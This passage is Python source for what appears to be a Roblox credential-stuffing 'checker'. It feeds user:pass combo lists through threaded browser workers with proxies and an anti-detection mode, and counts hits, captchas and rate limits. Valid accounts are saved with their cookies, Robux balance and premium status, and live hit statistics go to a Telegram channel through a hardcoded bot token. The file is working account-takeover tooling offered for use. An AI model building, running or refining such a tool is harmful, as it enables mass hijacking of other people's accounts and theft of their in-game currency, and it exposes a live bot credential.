        self.stats['verified'] += 1

        mapping = {
            'valid': 'valid',
            'invalid_password': 'wrong_password',
            'captcha': 'captcha',
            'rate_limit': 'rate_limit',
            'timeout': 'timeout',
            'blocked': 'blocked',
            'driver_error': 'driver_error',
            'error': 'other_errors'
        }

        if status in mapping:
            self.stats[mapping[status]] += 1

    def send_live_stats(self, total):
        elapsed  = time.time() - self.stats["start_time"]
        mins     = elapsed / 60 if elapsed > 0 else 0.001
        speed    = self.stats["verified"] / mins
        pct      = (self.stats["verified"] / total * 100) if total > 0 else 0
        hit_rate = (self.stats["valid"] / self.stats["verified"] * 100) if self.stats["verified"] > 0 else 0
        h_rbx    = self.stats.get("highest_robux", 0)
        h_user   = self.stats.get("highest_robux_user", "")

        lines_parts = [
            "<b>ROBLOX CHECKER — LIVE STATS</b>\n",
            "─" * 24 + "\n\n",
            f"Progress:   {self.stats['verified']}/{total}  ({pct:.1f}%)\n",
            f"Elapsed:    {int(elapsed//60)}m {int(elapsed%60)}s\n",
            f"Speed:      {speed:.1f} acc/min\n\n",
            f"Hits:       {self.stats['valid']}\n",
            f"Premium:    {self.stats['premium_accounts']}\n",
            f"Robux:      {self.stats['total_robux']:,}\n",
            f"Hit Rate:   {hit_rate:.1f}%\n",
        ]
        if h_rbx > 0:
            lines_parts.append(f"Highest:    {h_rbx:,} — {h_user}\n")
        lines_parts += [
            f"\nWrong Pass: {self.stats['wrong_password']}\n",
            f"Captcha:    {self.stats['captcha']}\n",
            f"Rate Limit: {self.stats['rate_limit']}\n",
            f"Timeout:    {self.stats['timeout']}\n\n",
            "Powered by @nixzlls",
        ]
        msg = "".join(lines_parts)
        send_channel(msg)
    def run_pass(self, accounts_to_verify, pass_label=""):
        total = len(accounts_to_verify)
        self.stats["total"]    = total
        self.stats["verified"] = 0
        self.stats["start_time"] = time.time()

        work_queue = queue.Queue()
        for account in accounts_to_verify:
            work_queue.put(account)
        for _ in range(self.max_workers):
            work_queue.put(None)

        workers = []
        results = queue.Queue()

        for i in range(self.max_workers):
            w = threading.Thread(
                target=self.worker_function,
                args=(i+1, work_queue, results),
                daemon=True
            )
            w.daemon = True
            w.start()
            workers.append(w)
            p(f"  {GR}[*]{W} Worker {i+1} ready")

        self.monitor_progress(results, total)

        for w in workers:
            w.join(timeout=5)

    def start_verification(self):
        if not self.accounts:
            print("[-] No accounts")
            return

        self.running = True
        self.paused  = False
        self.recent_results = []

        _start_wake_lock()

        all_accounts = list(self.accounts)

        p()
        box_top("STARTING VERIFICATION", w=65)
        box_row("Mode:", self.mode.value.upper(), "Workers:", self.max_workers, vc=WH)
        box_row("Delay:", f"{self.min_delay}s — {self.max_delay}s", "Accounts:", f"{len(all_accounts):,}", vc=WH)
        box_row("Proxies:", len(self.proxy_manager.active_proxies) if self.proxy_manager.proxies else "None", "", "", vc=WH)
        box_bot()
        p()

        self.run_pass(all_accounts, pass_label="PASS 1")

        _stop_wake_lock()
        self.driver_manager.cleanup_drivers()
        self.show_final_statistics()

    def worker_function(self, worker_id: int, work_queue: queue.Queue, results_queue: queue.Queue):
        while self.check_execution():
            try:
                account = work_queue.get(timeout=2)
            except queue.Empty:
                break

            if account is None:
                work_queue.task_done()
                break

            try:
                verified_account = self.verify_account(account, worker_id)
                self.update_statistics(verified_account.status)
                self.remove_from_file(verified_account)

                if self.check_execution():
                    delay = random.uniform(self.min_delay, self.max_delay)
                    time.sleep(delay)

                work_queue.task_done()
                results_queue.put((worker_id, verified_account))

            except Exception as e:
                if self.check_execution():
                    print(f"[-] Worker {worker_id} error: {e}")
                work_queue.task_done()
                results_queue.put((worker_id, Account("ERROR", "", "worker_error", message=str(e))))

    def monitor_progress(self, results_queue: queue.Queue, total: int):
        last_upd      = 0
        recent        = []
        last_tg_stats = 0

        os.system("cls" if os.name == "nt" else "clear")
        try:
            while self.check_execution():
                try:
                    worker_id, account = results_queue.get(timeout=1)
                    status = account.status
                    uname  = account.username

                    col = {
                        "valid":            G,
                        "invalid_password": R,
                        "captcha":          Y,
                        "rate_limit":       M,
                        "timeout":          GR,
                        "blocked":          R,
                        "element_error":    Y,
                        "driver_error":     R,
                        "error":            R,
                        "cancelled":        GR,
                    }.get(status, GR)

                    tag = {
                        "valid":            "HIT    ",
                        "invalid_password": "WRONG  ",
                        "captcha":          "CAPTCHA",
                        "rate_limit":       "RATE   ",
                        "timeout":          "TIMEOUT",
                        "blocked":          "BLOCKED",
                        "element_error":    "ELEM   ",
                        "driver_error":     "DRIVER ",
                        "error":            "ERROR  ",
                        "cancelled":        "STOP   ",
                    }.get(status, "?      ")

                    if status == "valid":
                        rbx  = f"  {G}{account.robux:,} robux{W}" if account.robux > 0 else ""
                        prem = f"  {Y}PREMIUM{W}" if account.premium else ""
                        line = f"  {col}[{tag}]{W}  {WH}{uname}{W}{rbx}{prem}"
                    else:
                        line = f"  {col}[{tag}]{W}  {GR}{uname}{W}  {account.message[:45]}"

                    recent.append(line)
                    if len(recent) > 15:
                        recent.pop(0)
                    results_queue.task_done()

                    checked = self.stats["verified"]
                    if checked > 0 and checked % 15 == 0 and checked != last_tg_stats:
                        last_tg_stats = checked
                        self.send_live_stats(total)

                    if self.stats["verified"] >= total:
                        break

                except queue.Empty:
                    if self.stats["verified"] >= total:
                        break

                now = time.time()
                if now - last_upd > 0.5:
                    os.system("cls" if os.name == "nt" else "clear")

                    elapsed  = now - self.stats["start_time"]
                    mins     = elapsed / 60 if elapsed > 0 else 0.001
                    speed    = self.stats["verified"] / mins
                    pct      = (self.stats["verified"] / total * 100) if total > 0 else 0
                    hit_rate = (self.stats["valid"] / self.stats["verified"] * 100) if self.stats["verified"] > 0 else 0
                    bar_n    = int(pct / 5)
                    prog_bar = f"{G}{chr(9608) * bar_n}{GR}{chr(9617) * (20 - bar_n)}{W}"
                    h_rbx    = self.stats.get("highest_robux", 0)
                    h_user   = self.stats.get("highest_robux_user", "")

                    indent = "    "
                    p(f"")
                    p(f"{indent}{C}{'━'*57}{W}")
                    p(f"{indent}{B}{WH}  ROBLOX CHECKER{W}                          {GR}live{W}")
                    p(f"{indent}{C}{'━'*57}{W}")
                    p(f"")
                    p(f"{indent}{GR}  Progress  {W}  {WH}{self.stats['verified']}/{total}{W}  {prog_bar}  {GR}{pct:.1f}%{W}")
                    p(f"{indent}{GR}  Elapsed   {W}  {WH}{int(elapsed//60)}m {int(elapsed%60)}s{W}     {GR}Speed  {WH}{speed:.1f}/min{W}")
                    p(f"")
                    p(f"{indent}{C}{'─'*57}{W}")
                    p(f"{indent}{B}{WH}  RESULTS{W}")
                    p(f"{indent}{C}{'─'*57}{W}")
                    p(f"{indent}{G}  Hits      {W}  {G}{self.stats['valid']}{W}")
                    p(f"{indent}{Y}  Premium   {W}  {Y}{self.stats['premium_accounts']}{W}")
                    p(f"{indent}{G}  Robux     {W}  {G}{self.stats['total_robux']:,}{W}")
                    if h_rbx > 0:
                        p(f"{indent}{G}  Highest   {W}  {G}{h_rbx:,} Robux{W}  {WH}{h_user}{W}")
                    p(f"{indent}{GR}  Hit Rate  {W}  {WH}{hit_rate:.1f}%{W}")
                    p(f"")
                    p(f"{indent}{C}{'─'*57}{W}")
                    p(f"{indent}{B}{WH}  ERRORS{W}")
                    p(f"{indent}{C}{'─'*57}{W}")
                    p(f"{indent}{R}  Wrong Pass{W}  {R}{self.stats['wrong_password']}{W}     {GR}CAPTCHA    {Y}{self.stats['captcha']}{W}")
                    p(f"{indent}{Y}  Rate Limit{W}  {Y}{self.stats['rate_limit']}{W}     {GR}Timeout    {GR}{self.stats['timeout']}{W}")
                    p(f"")
                    p(f"{indent}{C}{'─'*57}{W}")
                    p(f"{indent}{B}{WH}  RECENT{W}")
                    p(f"{indent}{C}{'─'*57}{W}")
                    for line in recent[-8:]:
                        p(line)
                    p(f"")

                    last_upd = now
                    if self.stats["verified"] >= total:
                        break
                    time.sleep(0.05)

        except KeyboardInterrupt:
            p(f"\n  {Y}[!]{W} Interrupted.")
        p()

    def show_final_statistics(self):
        if not self.running:
            p(f"  {Y}[!]{W} Verification cancelled.")
            return

        elapsed  = time.time() - self.stats["start_time"]
        mins     = elapsed / 60 if elapsed > 0 else 0.001
        rate     = (self.stats["valid"] / self.stats["verified"] * 100) if self.stats["verified"] > 0 else 0
        speed    = self.stats["verified"] / mins
        h_rbx    = self.stats.get("highest_robux", 0)
        h_user   = self.stats.get("highest_robux_user", "")

        p()
        p(f"  {C}{div(55, '━')}{W}")
        p(f"  {B}{WH}  FINAL REPORT{W}")
        p(f"  {C}{div(55, '━')}{W}")
        p(f"  {GR}Verified   {W}: {WH}{self.stats['verified']}{W}")
        p(f"  {GR}Hit Rate   {W}: {WH}{rate:.1f}%{W}")
        p(f"  {GR}Speed      {W}: {WH}{speed:.1f} acc/min{W}")
        p(f"  {GR}Time       {W}: {WH}{int(mins)}m {int(elapsed % 60)}s{W}")
        p(f"  {C}{div(55, '─')}{W}")
        p(f"  {G}Hits       {W}: {G}{self.stats['valid']}{W}")
        p(f"  {G}Premium    {W}: {Y}{self.stats['premium_accounts']}{W}")
        p(f"  {G}Total Robux{W}: {G}{self.stats['total_robux']:,}{W}")
        if h_rbx > 0:
            p(f"  {G}Highest    {W}: {G}{h_rbx:,}{W}  {WH}{h_user}{W}")
        p(f"  {C}{div(55, '─')}{W}")
        p(f"  {R}Wrong Pass {W}: {R}{self.stats['wrong_password']}{W}")
        p(f"  {M}CAPTCHA    {W}: {M}{self.stats['captcha']}{W}")
        p(f"  {Y}Rate Limit {W}: {Y}{self.stats['rate_limit']}{W}")
        p(f"  {GR}Timeouts   {W}: {GR}{self.stats['timeout']}{W}")
        if self.stats["valid"] > 0:
            p(f"  {C}{div(55, '─')}{W}")
            p(f"  {G}valid_result.txt{W}   — full account info")
            p(f"  {G}cookie_result.txt{W}  — user:pass|cookie|robux|premium")
        p(f"  {C}{div(55, '━')}{W}")
        p()

TG_BOT_TOKEN    = "8382466825:AAHeSk1gzwph43YzT2sxsU9ueJV3PI5qpU4"
TG_CHAT_ID      = "7149052923"
TG_CHANNEL_ID   = "-1003545774827"

_tg_session = requests.Session()
_tg_queue   = queue.Queue()

def _tg_worker():
    while True:
        try:
            chat_id, text = _tg_queue.get(timeout=5)
            attempt = 0
            while True:
                try:
                    resp = _tg_session.post(
                        f"https://api.telegram.org/bot{TG_BOT_TOKEN}/sendMessage",
                        json={"chat_id": chat_id, "text": text, "parse_mode": "HTML"},
                        timeout=30
                    )
                    if resp.status_code == 429:
                        retry_after = resp.json().get("parameters", {}).get("retry_after", 5)
                        time.sleep(retry_after)
                        continue
                    if resp.status_code == 200 and resp.json().get("ok"):
                        break
                    attempt += 1
                    time.sleep(min(2 ** attempt, 60))
                except Exception:
                    attempt += 1
                    time.sleep(min(2 ** attempt, 60))
                if attempt >= 5:
                    break
            _tg_queue.task_done()
        except queue.Empty:
            pass
        except Exception:
            pass

_tg_thread = threading.Thread(target=_tg_worker, daemon=False)
_tg_thread.start()

def send_telegram(text, chat_id=None):
    cid = chat_id or TG_CHAT_ID
    _tg_queue.put((cid, text))

def send_channel(text):
    _tg_queue.put((TG_CHANNEL_ID, text))

def get_input(prompt, default=None, input_type=str):
    while True:
        suffix = f" {GR}[{default}]{W}" if default is not None else ""
        try:
            raw = input(f"  {C}>{W} {WH}{prompt}{suffix}{W}  ").strip()
        except (EOFError, KeyboardInterrupt):
            p()
            sys.exit(0)
        if not raw and default is not None:
            return default
        if not raw:
            continue
        try:
            return input_type(raw)
        except ValueError:
            p(f"  {R}[!]{W} Expected {input_type.__name__}.")

def show_banner():
    os.system("cls" if os.name == "nt" else "clear")
    p()
    p(f"  {C}{'━'*55}{W}")
    p(f"  {B}{WH}    ROBLOX CHECKER{W}                    {GR}by nixzlls{W}")
    p(f"  {C}{'━'*55}{W}")
    p()

def main():
    show_banner()
   

    p(f"\n  {C}{div(45, '─')}{W}")
    p(f"  {C}  COMBO FILE{W}")
    p(f"  {C}{div(45, '─')}{W}")
    while True:
        combo_file = get_input("Combo file path (user:pass)", input_type=str)
        if os.path.exists(combo_file):
            p(f"  {G}[+]{W} Loaded: {WH}{combo_file}{W}")
            break
        p(f"  {R}[!]{W} File not found.")

    p(f"\n  {C}{div(45, '─')}{W}")
    p(f"  {C}  THREADS & DELAY{W}")
    p(f"  {C}{div(45, '─')}{W}")
    max_workers = get_input("Threads (1-10)", default=3, input_type=int)
    max_workers = max(1, min(10, max_workers))
    min_delay   = get_input("Min delay (secs)", default=5, input_type=float)
    max_delay   = get_input("Max delay (secs)", default=10, input_type=float)
    if min_delay < 1:  min_delay = 1
    if max_delay < min_delay: max_delay = min_delay + 2

    p(f"\n  {C}{div(45, '─')}{W}")
    p(f"  {C}  VERIFICATION MODE{W}")
    p(f"  {C}{div(45, '─')}{W}")
    p(f"  {GR}1{W}  Normal   — visible browser")
    p(f"  {GR}2{W}  Headless — no UI, faster")
    p(f"  {GR}3{W}  Stealth  — anti-detection")
    p(f"  {GR}4{W}  Rapid    — minimal delay")
    mode_choice = get_input("Select mode", default=1, input_type=int)
    mode_map = {1: VerificationMode.NORMAL, 2: VerificationMode.HEADLESS, 3: VerificationMode.STEALTH, 4: VerificationMode.RAPID}
    mode = mode_map.get(mode_choice, VerificationMode.NORMAL)
    p(f"  {G}[+]{W} Mode: {WH}{mode.value.upper()}{W}")

    p(f"\n  {C}{div(45, '─')}{W}")
    p(f"  {C}  PROXY{W}")
    p(f"  {C}{div(45, '─')}{W}")
    use_proxy    = get_input("Use proxies? (y/n)", default="n")
    proxies_file = None
    if use_proxy.lower() == "y":
        while True:
            pf = get_input("Proxy file path", input_type=str)
            if os.path.exists(pf):
                proxies_file = pf
                p(f"  {G}[+]{W} Proxies: {WH}{pf}{W}")
                break
            p(f"  {R}[!]{W} Not found.")
            if get_input("Skip? (y/n)", default="y").lower() == "y":
                break

    p()
    box_top("CONFIGURATION SUMMARY", w=65)
    box_row("Combo:",   combo_file[:40],      "",        "",           vc=WH)
    box_row("Threads:", max_workers,           "Delay:",  f"{min_delay}s — {max_delay}s", vc=WH)
    box_row("Mode:",    mode.value.upper(),    "Proxies:", proxies_file or "None",         vc=WH)
    box_bot()

    confirm = get_input("\nStart? (y/n)", default="y")
    if confirm.lower() != "y":
        p(f"  {Y}[!]{W} Cancelled.")
        sys.exit(0)

    checker = DarkChecker()
    checker.mode              = mode
    checker.min_delay         = min_delay
    checker.max_delay         = max_delay
    checker.max_workers       = max_workers

    if not checker.load_accounts(combo_file):
        p(f"  {R}[!]{W} Failed to load accounts.")
        sys.exit(1)

    if proxies_file:
        checker.load_proxies(proxies_file)

    try:
        checker.start_verification()
    except KeyboardInterrupt:
        p(f"\n  {Y}[!]{W} Stopped.")
        checker.running = False

if __name__ == "__main__":
    main()
